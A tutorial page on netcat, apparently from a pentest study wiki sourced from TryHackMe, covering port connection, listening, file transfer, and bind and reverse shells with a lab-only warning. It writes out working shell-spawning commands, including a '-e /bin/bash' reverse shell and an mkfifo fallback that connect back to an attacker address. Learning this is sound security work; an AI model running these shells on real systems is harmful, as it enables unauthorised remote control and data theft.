<!-- status: done -->
## WEB-BAS-02 · Netcat — the TCP/UDP swiss-army knife {#web-bas-02}

> ⚠️ **LAB ONLY.** Bind and reverse shells give remote command execution. Run them only against machines you own or are authorised to test. *Source: TryHackMe — commandlinefun.*

> **Level** Beginner → Intermediate · **Prereqs** [WEB-BAS-01](#web-bas-01) · **Goal** connect to a port, listen on a port, move files, and get or catch a shell.

### At a glance
**Definition:** Netcat (`nc`) — first released in 1995 — reads and writes raw data across TCP/UDP connections. If something speaks over a socket, `nc` can poke it.
**Think of it like:** a plain wire you can clip onto any port. One end talks, the other listens — files, text or a shell can travel down it.
**Maps to:** connect = banner-grab a service · listen = catch an inbound connection · transfer = pipe a file down the wire · bind/reverse shell = command execution.

### Connecting to a TCP/UDP port
~~~~bash
nc 10.10.10.5 80        # open a TCP connection (then type an HTTP request)
nc -u 10.10.10.5 53     # -u = UDP instead of TCP
nc -nv 10.10.10.5 22    # -n no DNS, -v verbose → quick banner grab
~~~~

### Listening on a port
~~~~bash
nc -lvnp 4444
# -l listen   -v verbose   -n no DNS   -p port
~~~~
This waits for an incoming connection on TCP **4444** — the basis of file transfer and reverse shells below.

### Transferring files
One side listens and writes what arrives to a file; the other side connects and sends a file in.

~~~~bash
# Receiver (listens, saves to disk):
nc -lvnp 4444 > incoming.bin
# Sender (connects, pushes the file):
nc 10.10.10.5 4444 < secret.txt
~~~~
Works for text **and** binary. Pairing `nc` with `dd` (a disk-copy utility) lets you stream a whole disk image across the wire.

### Bind shell (victim listens)
The victim opens a port and hands any connector a shell. The attacker connects to it.

~~~~bash
# On the victim (lab target):
nc -lvnp 4444 -e /bin/bash
# On the attacker:
nc 10.10.10.5 4444
~~~~

### Reverse shell (victim connects back)
The attacker listens; the victim dials home and hands over its shell. **Reverse shells are usually preferred** — the victim's *outbound* connection often sails through a firewall that would block an inbound one.

~~~~bash
# On the attacker (catch it first):
nc -lvnp 4444
# On the victim (lab target):
nc 10.10.11.9 4444 -e /bin/bash
~~~~

> **`-e` not available?** Many modern `nc` builds drop `-e`. Use a named-pipe fallback on the victim:
> ~~~~bash
> rm -f /tmp/f; mkfifo /tmp/f
> cat /tmp/f | /bin/bash -i 2>&1 | nc 10.10.11.9 4444 > /tmp/f
> ~~~~

### Common mistakes
- Forgetting `-n` → `nc` hangs on reverse DNS and looks "stuck".
- Listener and target port don't match → nothing connects.
- Expecting `-e` to exist everywhere → use the `mkfifo` fallback.

### Where this leads
A caught reverse shell is the start of the host-to-root phases in [WEB-MTH-02](#web-mth-02). Use the command-line skills from [WEB-BAS-01](#web-bas-01) to stabilise and work inside the shell.
